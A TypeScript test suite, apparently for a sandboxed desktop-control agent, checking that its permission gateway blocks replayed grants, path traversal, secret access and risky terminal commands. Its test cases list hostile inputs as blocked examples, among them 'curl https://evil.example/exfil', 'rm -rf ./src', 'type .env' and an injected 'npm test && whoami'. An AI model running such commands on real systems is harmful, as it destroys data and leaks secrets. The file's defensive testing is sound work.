import assert from 'node:assert/strict';
import {
  APPROVED_WORKSPACE_ROOTS,
  DesktopControlEngine,
  DesktopControlError,
  validateCanonicalWindowsWorkspacePath,
} from './desktopControl.ts';
import {
  CentralPermissionGateway,
  EMERGENCY_STOP_RESET_CONFIRMATION,
  type TrustedPermissionCaller,
} from './permissionGateway.ts';

/**
 * M12.1 & M12.2 — Local Worker Foundation, Desktop App & Filesystem QA
 * Strictly deterministic: 0 live AI calls, 0 real OS calls, 0 real disk I/O, 0 tokens.
 */

function makeOwner(ownerId = 'owner-m12', sessionId = 'sess-m12'): TrustedPermissionCaller {
  return {
    ownerId,
    sessionId,
    requestOrigin: 'owner_ui',
    runtimeIsPrivate: false,
  };
}

async function runSuite1WorkerContractsAuthEnvelopesAndRealOsGate(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  const desktop = new DesktopControlEngine({ permissionGateway: gateway });
  const owner = makeOwner();

  const snap = desktop.getSnapshot(owner.ownerId);
  assert.equal(snap.syntheticOnly, true);
  assert.equal(snap.realOsDisabled, true);
  assert.equal(snap.workers.length, 2);
  assert.equal(snap.workers[0].connectionStatus, 'synthetic_preview_ready');
  assert.equal(snap.workers[1].connectionStatus, 'offline_real_worker_disabled');
  assert.equal(snap.workers[1].enabled, false);

  // Authenticated signed envelope discovery succeeds
  const disc = await desktop.executeOperation(owner, {
    operation: 'worker_discover',
    envelopeNonce: 'unique-nonce-001',
  });
  assert.equal(disc.status, 'completed');
  assert.equal(disc.envelope.signatureVerified, true);
  assert.equal(disc.sideEffectsPerformed, false);
  assert.equal(disc.tokenBudget.actualTotalTokens, 0);

  // Nonce replay blocked fail-closed (409)
  await assert.rejects(
    () =>
      desktop.executeOperation(owner, {
        operation: 'worker_discover',
        envelopeNonce: 'unique-nonce-001',
      }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 409 &&
      err.code === 'WORKER_NONCE_REPLAY_BLOCKED',
  );

  // Unknown workerId fails closed (400)
  await assert.rejects(
    () =>
      desktop.executeOperation(owner, {
        workerId: 'evil_remote_worker' as never,
        operation: 'worker_discover',
      }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 400 &&
      err.code === 'INVALID_WORKER_ID',
  );

  // Envelope signature tamper rejected fail-closed (401)
  await assert.rejects(
    () =>
      desktop.executeOperation(owner, {
        operation: 'worker_discover',
        envelopeSignatureOverride: 'deadbeef'.repeat(8),
      }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 401 &&
      err.code === 'WORKER_AUTH_ENVELOPE_INVALID',
  );

  // Expired worker envelope rejected fail-closed (401)
  await assert.rejects(
    () =>
      desktop.executeOperation(owner, {
        operation: 'worker_discover',
        envelopeExpiresAtMsOverride: Date.now() - 1000,
      }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 401 &&
      err.code === 'WORKER_AUTH_ENVELOPE_EXPIRED',
  );

  // Real Tauri Windows worker is permanently fail-closed (403)
  await assert.rejects(
    () =>
      desktop.executeOperation(owner, {
        workerId: 'tauri_windows_local_worker',
        operation: 'app_discover',
      }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 403 &&
      err.code === 'REAL_OS_EXECUTION_DISABLED',
  );
}

async function runSuite2DesktopApplicationManagementAndM10Approvals(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  const desktop = new DesktopControlEngine({ permissionGateway: gateway });
  const owner = makeOwner();

  // Read-only discovery succeeds without approval
  const discovered = await desktop.executeOperation(owner, { operation: 'app_discover' });
  assert.equal(discovered.status, 'completed');
  assert.ok((discovered.resultData?.apps?.length ?? 0) >= 5);

  // Restricted elevated PowerShell is unconditionally blocked
  const restricted = await desktop.executeOperation(owner, {
    operation: 'app_open',
    appId: 'powershell_admin',
    requestApprovalIfNeeded: true,
  });
  assert.equal(restricted.status, 'blocked');
  assert.equal(restricted.blockReasonCode, 'RESTRICTED_APP_BLOCKED');

  // Opening/switching/closing normal app without grant blocks by default
  const blockedNoGrant = await desktop.executeOperation(owner, {
    operation: 'app_open',
    appId: 'obsidian',
    requestApprovalIfNeeded: false,
  });
  assert.equal(blockedNoGrant.status, 'blocked');
  assert.equal(blockedNoGrant.blockReasonCode, 'APPROVAL_REQUIRED');

  // Private context denies app mutation by default and redacts target
  const privDenied = await desktop.executeOperation(owner, {
    operation: 'app_open',
    appId: 'obsidian',
    isPrivate: true,
    requestApprovalIfNeeded: true,
  });
  assert.equal(privDenied.status, 'blocked');
  assert.equal(privDenied.permissionCheck.reasonCode, 'PRIVATE_CONTEXT_DENIED');
  assert.equal(privDenied.targetSummary, '[Private desktop target redacted]');

  // Queue M10.2 approval -> Allow Once -> Execute -> Replay blocked!
  const queued = await desktop.executeOperation(owner, {
    operation: 'app_open',
    appId: 'obsidian',
    requestApprovalIfNeeded: true,
  });
  assert.equal(queued.status, 'awaiting_approval');
  const reqId = queued.permissionCheck.approvalRequestId;
  assert.ok(reqId);

  const dec = await gateway.decideApprovalRequest(owner, reqId!, 'allow_once', {
    autoResume: false,
  });
  assert.equal(dec.decided, true);
  const grantId = dec.grant?.grantId;
  assert.ok(grantId);

  const opened = await desktop.executeOperation(owner, {
    operation: 'app_open',
    appId: 'obsidian',
    grantId,
  });
  assert.equal(opened.status, 'completed');
  assert.equal(opened.resultData?.affectedApp?.state, 'running');
  assert.equal(opened.resultData?.affectedApp?.focused, true);

  // Replay of consumed single-use grant fails closed
  const replay = await desktop.executeOperation(owner, {
    operation: 'app_open',
    appId: 'obsidian',
    grantId,
  });
  assert.equal(replay.status, 'blocked');
  assert.equal(replay.permissionCheck.reasonCode, 'GRANT_REPLAY_DETECTED');

  // Switch & Close with fresh approvals
  const qSwitch = await desktop.executeOperation(owner, {
    operation: 'app_switch',
    appId: 'edge_browser',
    requestApprovalIfNeeded: true,
  });
  const decSwitch = await gateway.decideApprovalRequest(
    owner,
    qSwitch.permissionCheck.approvalRequestId!,
    'allow_once',
    { autoResume: false },
  );
  const switched = await desktop.executeOperation(owner, {
    operation: 'app_switch',
    appId: 'edge_browser',
    grantId: decSwitch.grant!.grantId,
  });
  assert.equal(switched.status, 'completed');
  assert.equal(switched.resultData?.affectedApp?.focused, true);

  const qClose = await desktop.executeOperation(owner, {
    operation: 'app_close',
    appId: 'obsidian',
    requestApprovalIfNeeded: true,
  });
  const decClose = await gateway.decideApprovalRequest(
    owner,
    qClose.permissionCheck.approvalRequestId!,
    'allow_once',
    { autoResume: false },
  );
  const closed = await desktop.executeOperation(owner, {
    operation: 'app_close',
    appId: 'obsidian',
    grantId: decClose.grant!.grantId,
  });
  assert.equal(closed.status, 'completed');
  assert.equal(closed.resultData?.affectedApp?.state, 'stopped');
}

async function runSuite3CanonicalPathTraversalSymlinkAndSensitiveGuards(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  const desktop = new DesktopControlEngine({ permissionGateway: gateway });
  const owner = makeOwner();

  // Direct canonical path validator checks
  assert.equal(
    validateCanonicalWindowsWorkspacePath(
      'C:/Users/Owner/BloomWorkspace/Projects/../../Windows/System32/cmd.exe',
    ).reasonCode,
    'PATH_TRAVERSAL_BLOCKED',
  );
  assert.equal(
    validateCanonicalWindowsWorkspacePath(
      'C:/Users/Owner/BloomWorkspace/Projects/%2e%2e/secret.txt',
    ).reasonCode,
    'PATH_TRAVERSAL_BLOCKED',
  );
  assert.equal(
    validateCanonicalWindowsWorkspacePath('\\\\attacker-server\\share\\file.txt').reasonCode,
    'UNC_OR_DEVICE_PATH_BLOCKED',
  );
  assert.equal(
    validateCanonicalWindowsWorkspacePath('\\\\?\\C:\\Windows\\System32\\cmd.exe').reasonCode,
    'UNC_OR_DEVICE_PATH_BLOCKED',
  );
  assert.equal(
    validateCanonicalWindowsWorkspacePath('C:/Users/Owner/BloomWorkspace/Projects/CON.txt')
      .reasonCode,
    'UNC_OR_DEVICE_PATH_BLOCKED',
  );
  assert.equal(
    validateCanonicalWindowsWorkspacePath(
      'C:/Users/Owner/BloomWorkspace/Projects/roadmap-m12.md:hidden_stream',
    ).reasonCode,
    'ALTERNATE_DATA_STREAM_BLOCKED',
  );
  assert.equal(
    validateCanonicalWindowsWorkspacePath('C:/Windows/System32/drivers/etc/hosts').reasonCode,
    'PATH_OUTSIDE_APPROVED_SCOPE',
  );
  assert.equal(
    validateCanonicalWindowsWorkspacePath('C:/Users/Owner/BloomWorkspace/Projects/roadmap-m12.md')
      .valid,
    true,
  );

  // Symlink escape attempt blocked
  const sym = await desktop.executeOperation(owner, {
    operation: 'fs_inspect',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/escape-link',
  });
  assert.equal(sym.status, 'blocked');
  assert.equal(sym.blockReasonCode, 'SYMLINK_OR_REPARSE_POINT_BLOCKED');

  // Child path traversing through NTFS junction blocked
  const junctionChild = await desktop.executeOperation(owner, {
    operation: 'fs_inspect',
    path: 'C:/Users/Owner/BloomWorkspace/Documents/ssh-junction/id_rsa',
  });
  assert.equal(junctionChild.status, 'blocked');
  assert.equal(junctionChild.blockReasonCode, 'SYMLINK_OR_REPARSE_POINT_BLOCKED');

  // Protected .env secret file blocked
  const envFile = await desktop.executeOperation(owner, {
    operation: 'fs_inspect',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/.env',
  });
  assert.equal(envFile.status, 'blocked');
  assert.equal(envFile.blockReasonCode, 'SENSITIVE_FILE_BLOCKED');

  // Deleting, renaming, or moving an approved root directory is unconditionally blocked
  const delRoot = await desktop.executeOperation(owner, {
    operation: 'fs_delete',
    path: APPROVED_WORKSPACE_ROOTS[0].canonicalPath,
    requestApprovalIfNeeded: true,
  });
  assert.equal(delRoot.status, 'blocked');
  assert.equal(delRoot.blockReasonCode, 'PROTECTED_ROOT_BLOCKED');

  const renameRoot = await desktop.executeOperation(owner, {
    operation: 'fs_rename',
    path: APPROVED_WORKSPACE_ROOTS[0].canonicalPath,
    newName: 'ProjectsRenamed',
    requestApprovalIfNeeded: true,
  });
  assert.equal(renameRoot.status, 'blocked');
  assert.equal(renameRoot.blockReasonCode, 'PROTECTED_ROOT_BLOCKED');
}

async function runSuite4FilesystemReadAndApprovedMutationWorkflows(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  const desktop = new DesktopControlEngine({ permissionGateway: gateway });
  const owner = makeOwner();

  const approveAndRun = async (input: Parameters<typeof desktop.executeOperation>[1]) => {
    const queued = await desktop.executeOperation(owner, {
      ...input,
      requestApprovalIfNeeded: true,
    });
    assert.equal(queued.status, 'awaiting_approval');
    const dec = await gateway.decideApprovalRequest(
      owner,
      queued.permissionCheck.approvalRequestId!,
      'allow_once',
      { autoResume: false },
    );
    assert.equal(dec.decided, true);
    return desktop.executeOperation(owner, {
      ...input,
      grantId: dec.grant!.grantId,
      requestApprovalIfNeeded: false,
    });
  };

  // Search excludes symlinks and sensitive .env files
  const search = await desktop.executeOperation(owner, {
    operation: 'fs_search',
    path: 'C:/Users/Owner/BloomWorkspace/Projects',
  });
  assert.equal(search.status, 'completed');
  const names = (search.resultData?.matchedEntries ?? []).map((e) => e.name);
  assert.ok(names.includes('roadmap-m12.md'));
  assert.ok(!names.includes('.env'));
  assert.ok(!names.includes('escape-link'));

  // Inspect safe file
  const inspected = await desktop.executeOperation(owner, {
    operation: 'fs_inspect',
    path: 'C:/Users/Owner/BloomWorkspace/Documents/draft-notes.md',
  });
  assert.equal(inspected.status, 'completed');
  assert.equal(inspected.resultData?.inspectedEntry?.name, 'draft-notes.md');

  // Organize DownloadsStaging with M10 Allow Once
  const organized = await approveAndRun({
    operation: 'fs_organize',
    path: 'C:/Users/Owner/BloomWorkspace/DownloadsStaging',
  });
  assert.equal(organized.status, 'completed');
  assert.equal(organized.resultData?.organizedPlan?.length, 3);
  assert.equal(organized.sideEffectsPerformed, false);

  // Rename draft-notes.md -> draft-notes-v2.md
  const renamed = await approveAndRun({
    operation: 'fs_rename',
    path: 'C:/Users/Owner/BloomWorkspace/Documents/draft-notes.md',
    newName: 'draft-notes-v2.md',
  });
  assert.equal(renamed.status, 'completed');
  assert.equal(
    renamed.resultData?.movedOrRenamed?.toPath,
    'C:/Users/Owner/BloomWorkspace/Documents/draft-notes-v2.md',
  );

  // Move across approved roots (Documents -> Projects)
  const moved = await approveAndRun({
    operation: 'fs_move',
    path: 'C:/Users/Owner/BloomWorkspace/Documents/draft-notes-v2.md',
    destinationPath: 'C:/Users/Owner/BloomWorkspace/Projects/draft-notes-v2.md',
  });
  assert.equal(moved.status, 'completed');
  assert.equal(
    moved.resultData?.movedOrRenamed?.toPath,
    'C:/Users/Owner/BloomWorkspace/Projects/draft-notes-v2.md',
  );

  // Soft-delete moved file to synthetic trash sandbox
  const deleted = await approveAndRun({
    operation: 'fs_delete',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/draft-notes-v2.md',
  });
  assert.equal(deleted.status, 'completed');
  assert.equal(deleted.resultData?.deletedEntry?.mode, 'synthetic_trash_sandbox');
  assert.equal(
    desktop
      .getSnapshot(owner.ownerId)
      .filesystemEntries.some(
        (e) => e.canonicalPath === 'C:/Users/Owner/BloomWorkspace/Projects/draft-notes-v2.md',
      ),
    false,
  );
}

async function runSuite5BudgetCancellationEmergencyStopAndOwnerIsolation(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  let engineRef: DesktopControlEngine | null = null;
  const cancellable = new DesktopControlEngine({
    permissionGateway: gateway,
    onBeforeExecute: (runId) => {
      engineRef?.cancelRun('owner-m12', runId, 'cancelled_by_owner');
    },
  });
  engineRef = cancellable;
  const owner = makeOwner();
  const ownerB = makeOwner('owner-b', 'sess-b');

  // Mid-flight cancellation
  const cancelled = await cancellable.executeOperation(owner, { operation: 'app_discover' });
  assert.equal(cancelled.status, 'cancelled');
  assert.equal(cancelled.blockReasonCode, 'CANCELLED_BY_OWNER');

  // M06A Token budget ceiling
  const desktop = new DesktopControlEngine({ permissionGateway: gateway });
  await assert.rejects(
    () =>
      desktop.executeOperation(owner, {
        operation: 'fs_organize',
        path: 'C:/Users/Owner/BloomWorkspace/DownloadsStaging',
        maxTokenBudget: 400, // below 850 estimated tokens for fs_organize
      }),
    (err: unknown) =>
      err instanceof DesktopControlError && err.code === 'TOKEN_BUDGET_EXCEEDED',
  );

  // Emergency Stop blocks operations (423) and marks workers emergency_stopped
  gateway.activateEmergencyStop(owner, 'M12 emergency stop test');
  assert.equal(desktop.getSnapshot(owner.ownerId).workers[0].connectionStatus, 'emergency_stopped');
  await assert.rejects(
    () => desktop.executeOperation(owner, { operation: 'app_discover' }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 423 &&
      err.code === 'EMERGENCY_STOP_ACTIVE',
  );

  const reset = gateway.resetEmergencyStop(owner, {
    confirmation: EMERGENCY_STOP_RESET_CONFIRMATION,
  });
  assert.equal(reset.reset, true);

  // Cross-owner isolation & logout clearOwnerState
  const okRun = await desktop.executeOperation(owner, { operation: 'app_discover' });
  assert.equal(okRun.status, 'completed');
  assert.equal(desktop.getSnapshot(ownerB.ownerId).history.length, 0);
  assert.equal(desktop.deleteHistoryEntry(ownerB.ownerId, okRun.runId), false);
  desktop.clearOwnerState(owner.ownerId);
  assert.equal(desktop.getSnapshot(owner.ownerId).history.length, 0);
}

async function runSuite6M123ScreenClipboardAndBoundedInputSecurity(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  const desktop = new DesktopControlEngine({ permissionGateway: gateway });
  const owner = makeOwner();

  const approveAndRun = async (input: Parameters<typeof desktop.executeOperation>[1]) => {
    const queued = await desktop.executeOperation(owner, {
      ...input,
      requestApprovalIfNeeded: true,
    });
    assert.equal(queued.status, 'awaiting_approval');
    const dec = await gateway.decideApprovalRequest(
      owner,
      queued.permissionCheck.approvalRequestId!,
      'allow_once',
      { autoResume: false },
    );
    assert.equal(dec.decided, true);
    return desktop.executeOperation(owner, {
      ...input,
      grantId: dec.grant!.grantId,
      requestApprovalIfNeeded: false,
    });
  };

  // Restricted password manager window capture unconditionally blocked
  const vaultBlocked = await desktop.executeOperation(owner, {
    operation: 'screen_inspect',
    screenId: 'scr_password_manager',
    requestApprovalIfNeeded: true,
  });
  assert.equal(vaultBlocked.status, 'blocked');
  assert.equal(vaultBlocked.blockReasonCode, 'RESTRICTED_WINDOW_CAPTURE_BLOCKED');

  // Screen capture requires explicit approval; private context denied by default
  const privCapture = await desktop.executeOperation(owner, {
    operation: 'screen_inspect',
    screenId: 'scr_vscode_main',
    isPrivate: true,
    requestApprovalIfNeeded: true,
  });
  assert.equal(privCapture.status, 'blocked');
  assert.equal(privCapture.permissionCheck.reasonCode, 'PRIVATE_CONTEXT_DENIED');

  // Approved screen inspection redacts secrets/emails and neutralizes prompt-injection directives
  const scrInspected = await approveAndRun({
    operation: 'screen_inspect',
    screenId: 'scr_vscode_main',
    screenScope: 'editor_pane',
  });
  assert.equal(scrInspected.status, 'completed');
  const scrData = scrInspected.resultData?.screenInspection;
  assert.ok(scrData);
  assert.equal(scrData.canAuthorizeActions, false);
  assert.equal(scrData.realCaptureDisabled, true);
  assert.ok(scrData.redactionsApplied >= 2);
  assert.ok(scrData.injectionSignalsNeutralized >= 1);
  assert.ok(!scrData.redactedLines.join('\n').includes('sk-syntheticDemoSecretKey'));
  assert.ok(!scrData.redactedLines.join('\n').includes('owner.demo@example.com'));

  // Approved screenshot analysis returns structured UI elements with zero live AI tokens
  const scrAnalyzed = await approveAndRun({
    operation: 'screen_analyze',
    screenId: 'scr_edge_docs',
    screenScope: 'active_window',
  });
  assert.equal(scrAnalyzed.status, 'completed');
  assert.equal(scrAnalyzed.tokenBudget.actualTotalTokens, 0);
  assert.ok((scrAnalyzed.resultData?.screenAnalysis?.redactionsApplied ?? 0) >= 1);

  // Clipboard read requires explicit approval & automatically redacts secrets + injection
  const clipRead = await approveAndRun({ operation: 'clipboard_read' });
  assert.equal(clipRead.status, 'completed');
  const clip = clipRead.resultData?.clipboard;
  assert.ok(clip);
  assert.equal(clip.canAuthorizeActions, false);
  assert.ok(clip.redactionsApplied >= 2);
  assert.ok(clip.injectionSignalsNeutralized >= 1);
  assert.ok(!clip.redactedContent.includes('sk-syntheticClipKey'));

  // Clipboard write blocks secrets & binds exact content hash to M10 grant
  const secretClipWrite = await desktop.executeOperation(owner, {
    operation: 'clipboard_write',
    clipboardText: 'api_key=sk-secretShouldNeverWrite12345',
    requestApprovalIfNeeded: true,
  });
  assert.equal(secretClipWrite.status, 'blocked');
  assert.equal(secretClipWrite.blockReasonCode, 'SENSITIVE_CLIPBOARD_WRITE_BLOCKED');

  const qClip = await desktop.executeOperation(owner, {
    operation: 'clipboard_write',
    clipboardText: 'Safe approved note A',
    requestApprovalIfNeeded: true,
  });
  const decClip = await gateway.decideApprovalRequest(
    owner,
    qClip.permissionCheck.approvalRequestId!,
    'allow_once',
    { autoResume: false },
  );
  // Tampering clipboard text after approval MUST fail parameter binding!
  const tamperedClip = await desktop.executeOperation(owner, {
    operation: 'clipboard_write',
    clipboardText: 'Tampered different note B',
    grantId: decClip.grant!.grantId,
  });
  assert.equal(tamperedClip.status, 'blocked');
  assert.equal(tamperedClip.permissionCheck.reasonCode, 'GRANT_PARAMS_MISMATCH');

  // Bounded mouse & keyboard checks: out-of-bounds, terminal target, and Win+R blocked
  const oobMouse = await desktop.executeOperation(owner, {
    operation: 'input_mouse',
    appId: 'vscode',
    mouseX: 5000,
    mouseY: 200,
    requestApprovalIfNeeded: true,
  });
  assert.equal(oobMouse.status, 'blocked');
  assert.equal(oobMouse.blockReasonCode, 'INPUT_BOUNDS_EXCEEDED');

  const termInput = await desktop.executeOperation(owner, {
    operation: 'input_keyboard',
    appId: 'windows_terminal',
    keyboardText: 'whoami',
    requestApprovalIfNeeded: true,
  });
  assert.equal(termInput.status, 'blocked');
  assert.equal(termInput.blockReasonCode, 'RESTRICTED_APP_BLOCKED');

  const winR = await desktop.executeOperation(owner, {
    operation: 'input_keyboard',
    appId: 'vscode',
    keyboardShortcut: 'Win+R',
    requestApprovalIfNeeded: true,
  });
  assert.equal(winR.status, 'blocked');
  assert.equal(winR.blockReasonCode, 'RESTRICTED_SHORTCUT_BLOCKED');

  // Approved bounded click & safe shortcut succeed with zero host side effects
  const clickOk = await approveAndRun({
    operation: 'input_mouse',
    appId: 'vscode',
    mouseX: 420,
    mouseY: 240,
    mouseButton: 'left',
  });
  assert.equal(clickOk.status, 'completed');
  assert.equal(clickOk.resultData?.inputAction?.realInputDisabled, true);

  const keyOk = await approveAndRun({
    operation: 'input_keyboard',
    appId: 'vscode',
    keyboardShortcut: 'Ctrl+S',
  });
  assert.equal(keyOk.status, 'completed');
  assert.equal(keyOk.resultData?.inputAction?.shortcutUsed, 'Ctrl+S');
}

async function runSuite7M124TerminalPolicyAndCodingWorkflows(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  const desktop = new DesktopControlEngine({ permissionGateway: gateway });
  const owner = makeOwner();

  const approveAndRun = async (input: Parameters<typeof desktop.executeOperation>[1]) => {
    const queued = await desktop.executeOperation(owner, {
      ...input,
      requestApprovalIfNeeded: true,
    });
    assert.equal(queued.status, 'awaiting_approval');
    const dec = await gateway.decideApprovalRequest(
      owner,
      queued.permissionCheck.approvalRequestId!,
      'allow_once',
      { autoResume: false },
    );
    assert.equal(dec.decided, true);
    return desktop.executeOperation(owner, {
      ...input,
      grantId: dec.grant!.grantId,
      requestApprovalIfNeeded: false,
    });
  };

  // Code inspection & debugging succeed read-only inside Projects root
  const codeInsp = await desktop.executeOperation(owner, {
    operation: 'code_inspect',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/src/tokenBudget.ts',
  });
  assert.equal(codeInsp.status, 'completed');
  assert.ok((codeInsp.resultData?.codeInspection?.symbols.length ?? 0) >= 2);

  const codeDbg = await desktop.executeOperation(owner, {
    operation: 'code_debug',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/src/tokenBudget.ts',
    debugSymptom: 'Negative step count handling',
  });
  assert.equal(codeDbg.status, 'completed');
  assert.equal(codeDbg.resultData?.codeDebug?.zeroLiveAiTokens, true);

  // Code inspection outside Projects root or on .env blocked
  const envCode = await desktop.executeOperation(owner, {
    operation: 'code_inspect',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/.env',
  });
  assert.equal(envCode.status, 'blocked');
  assert.equal(envCode.blockReasonCode, 'SENSITIVE_FILE_BLOCKED');

  // Proposed code edit blocks hardcoded secrets and requires exact patch approval
  const secretPatch = await desktop.executeOperation(owner, {
    operation: 'code_propose_edit',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/src/tokenBudget.ts',
    proposedPatch: '+ const api_key = "sk-hardcodedLeak999999999";',
    requestApprovalIfNeeded: true,
  });
  assert.equal(secretPatch.status, 'blocked');
  assert.equal(secretPatch.blockReasonCode, 'SENSITIVE_FILE_BLOCKED');

  const editOk = await approveAndRun({
    operation: 'code_propose_edit',
    path: 'C:/Users/Owner/BloomWorkspace/Projects/src/tokenBudget.ts',
    proposedPatch: '+ const safeSteps = Math.max(0, steps);',
  });
  assert.equal(editOk.status, 'completed');
  assert.equal(editOk.resultData?.proposedEdit?.realDiskWriteDisabled, true);

  // Restricted command policies MUST block injection, elevation, credentials, destruction, network, and non-allowlisted commands
  const restrictedCases: Array<{ command: string; expected: string }> = [
    { command: 'npm test && whoami', expected: 'COMMAND_INJECTION_BLOCKED' },
    { command: 'npm test; dir', expected: 'COMMAND_INJECTION_BLOCKED' },
    { command: 'sudo npm test', expected: 'ELEVATED_EXECUTION_BLOCKED' },
    { command: 'pwsh -EncodedCommand AAA', expected: 'ELEVATED_EXECUTION_BLOCKED' },
    { command: 'printenv', expected: 'CREDENTIAL_ACCESS_BLOCKED' },
    { command: 'type .env', expected: 'CREDENTIAL_ACCESS_BLOCKED' },
    { command: 'rm -rf ./src', expected: 'DESTRUCTIVE_COMMAND_BLOCKED' },
    { command: 'git reset --hard HEAD~1', expected: 'DESTRUCTIVE_COMMAND_BLOCKED' },
    { command: 'curl https://evil.example/exfil', expected: 'UNAUTHORIZED_NETWORK_BLOCKED' },
    { command: 'npm publish', expected: 'UNAUTHORIZED_NETWORK_BLOCKED' },
    { command: 'node custom-unapproved.js', expected: 'COMMAND_NOT_ALLOWLISTED' },
  ];
  for (const tc of restrictedCases) {
    const res = await desktop.executeOperation(owner, {
      operation: 'terminal_run',
      command: tc.command,
      workingDirectory: 'C:/Users/Owner/BloomWorkspace/Projects',
      requestApprovalIfNeeded: true,
    });
    assert.equal(res.status, 'blocked', `Expected block for: ${tc.command}`);
    assert.equal(res.blockReasonCode, tc.expected, `Wrong block code for: ${tc.command}`);
  }

  // Working directory outside Projects root (e.g. Documents or Windows) is blocked
  const badCwd = await desktop.executeOperation(owner, {
    operation: 'terminal_run',
    command: 'npm test',
    workingDirectory: 'C:/Users/Owner/BloomWorkspace/Documents',
    requestApprovalIfNeeded: true,
  });
  assert.equal(badCwd.status, 'blocked');
  assert.equal(badCwd.blockReasonCode, 'PATH_OUTSIDE_APPROVED_SCOPE');

  // terminal_prepare returns policy assessment without executing anything
  const prep = await desktop.executeOperation(owner, {
    operation: 'terminal_prepare',
    command: 'npm run lint',
    workingDirectory: 'C:/Users/Owner/BloomWorkspace/Projects',
  });
  assert.equal(prep.status, 'completed');
  assert.equal(prep.resultData?.terminalAssessment?.allowedForApproval, true);
  assert.equal(prep.resultData?.terminalExecution, undefined);

  // Exact command & working-directory parameter binding: tampering command after approval fails!
  const qTerm = await desktop.executeOperation(owner, {
    operation: 'terminal_run',
    command: 'npm run lint',
    workingDirectory: 'C:/Users/Owner/BloomWorkspace/Projects',
    requestApprovalIfNeeded: true,
  });
  const decTerm = await gateway.decideApprovalRequest(
    owner,
    qTerm.permissionCheck.approvalRequestId!,
    'allow_once',
    { autoResume: false },
  );
  const tamperedCmd = await desktop.executeOperation(owner, {
    operation: 'terminal_run',
    command: 'npm test', // changed from approved 'npm run lint'!
    workingDirectory: 'C:/Users/Owner/BloomWorkspace/Projects',
    grantId: decTerm.grant!.grantId,
  });
  assert.equal(tamperedCmd.status, 'blocked');
  assert.equal(tamperedCmd.permissionCheck.reasonCode, 'GRANT_PARAMS_MISMATCH');

  // Approved exact command executes in synthetic sandbox with zero real shell process
  const runOk = await approveAndRun({
    operation: 'terminal_run',
    command: 'npm test',
    workingDirectory: 'C:/Users/Owner/BloomWorkspace/Projects',
  });
  assert.equal(runOk.status, 'completed');
  assert.equal(runOk.resultData?.terminalExecution?.exitCode, 0);
  assert.equal(runOk.resultData?.terminalExecution?.realShellDisabled, true);
  assert.equal(runOk.sideEffectsPerformed, false);

  // Approved code_test_run succeeds
  const testOk = await approveAndRun({
    operation: 'code_test_run',
    workingDirectory: 'C:/Users/Owner/BloomWorkspace/Projects',
    testSuite: 'vitest run',
  });
  assert.equal(testOk.status, 'completed');
  assert.equal(testOk.resultData?.terminalExecution?.canonicalCommand, 'vitest run');
}

async function runSuite8M125CrossBoundaryConcurrencyAndEmergencyStopQA(): Promise<void> {
  const gateway = new CentralPermissionGateway();
  const gate: { release: (() => void) | null; started: (() => void) | null } = {
    release: null,
    started: null,
  };
  const blockerReady = new Promise<void>((resolve) => {
    gate.started = resolve;
  });
  const desktop = new DesktopControlEngine({
    permissionGateway: gateway,
    onBeforeExecute: async () => {
      gate.started?.();
      await new Promise<void>((resolve) => {
        gate.release = resolve;
      });
    },
  });
  const ownerA = makeOwner('owner-a-m125', 'sess-a');
  const ownerB = makeOwner('owner-b-m125', 'sess-b');

  // Start an in-flight read run for ownerA
  const inflightPromise = desktop.executeOperation(ownerA, { operation: 'code_inspect' });
  await blockerReady;

  // Concurrent second operation for ownerA must fail closed (409)
  await assert.rejects(
    () => desktop.executeOperation(ownerA, { operation: 'terminal_prepare', command: 'npm test' }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 409 &&
      err.code === 'DESKTOP_RUN_ALREADY_ACTIVE',
  );

  // Emergency stop during in-flight run aborts ownerA cleanly without affecting ownerB
  gateway.activateEmergencyStop(ownerA, 'M12.5 in-flight stop');
  desktop.abortActiveRunsForOwner(ownerA.ownerId, 'emergency_stop');
  gate.release?.();

  const abortedRun = await inflightPromise;
  assert.equal(abortedRun.status, 'cancelled');
  assert.equal(abortedRun.blockReasonCode, 'EMERGENCY_STOP_ACTIVE');

  // ownerA remains blocked on terminal/screen until explicit reset; ownerB remains isolated
  await assert.rejects(
    () =>
      desktop.executeOperation(ownerA, {
        operation: 'screen_inspect',
        screenId: 'scr_vscode_main',
      }),
    (err: unknown) =>
      err instanceof DesktopControlError &&
      err.status === 423 &&
      err.code === 'EMERGENCY_STOP_ACTIVE',
  );

  // Release blocker for ownerB check on separate non-blocking engine
  const isolated = new DesktopControlEngine({ permissionGateway: gateway });
  const ownerBRun = await isolated.executeOperation(ownerB, {
    operation: 'terminal_prepare',
    command: 'git status',
  });
  assert.equal(ownerBRun.status, 'completed');

  // Explicit reset re-enables ownerA without auto-resuming aborted work
  const reset = gateway.resetEmergencyStop(ownerA, {
    confirmation: EMERGENCY_STOP_RESET_CONFIRMATION,
  });
  assert.equal(reset.reset, true);
  assert.equal(isolated.getSnapshot(ownerA.ownerId).activeRunId, null);
}

async function main(): Promise<void> {
  await runSuite1WorkerContractsAuthEnvelopesAndRealOsGate();
  await runSuite2DesktopApplicationManagementAndM10Approvals();
  await runSuite3CanonicalPathTraversalSymlinkAndSensitiveGuards();
  await runSuite4FilesystemReadAndApprovedMutationWorkflows();
  await runSuite5BudgetCancellationEmergencyStopAndOwnerIsolation();
  await runSuite6M123ScreenClipboardAndBoundedInputSecurity();
  await runSuite7M124TerminalPolicyAndCodingWorkflows();
  await runSuite8M125CrossBoundaryConcurrencyAndEmergencyStopQA();
  console.log(
